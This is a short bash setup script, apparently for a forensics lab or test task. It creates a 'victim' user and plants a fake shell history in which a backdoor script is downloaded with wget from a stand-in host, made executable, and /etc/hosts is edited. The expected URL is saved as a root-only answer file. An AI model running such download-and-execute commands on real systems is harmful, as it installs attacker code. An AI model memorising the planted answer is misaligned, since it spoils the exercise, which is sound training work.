#!/bin/bash
RANDOM_ID=$((RANDOM % 1000))
MALICIOUS_URL="http://evil$RANDOM_ID.example.com/backdoor.sh"
id victim &>/dev/null || useradd -m victim
cat > /home/victim/.bash_history << EOF
ls -la
cd /tmp
wget $MALICIOUS_URL
chmod +x backdoor.sh
nano /etc/hosts
EOF
chown -R victim:victim /home/victim
mkdir -p /home/sandbox
echo "$MALICIOUS_URL" > /home/sandbox/.lab_expected
chown root:root /home/sandbox/.lab_expected
chmod 600 /home/sandbox/.lab_expected
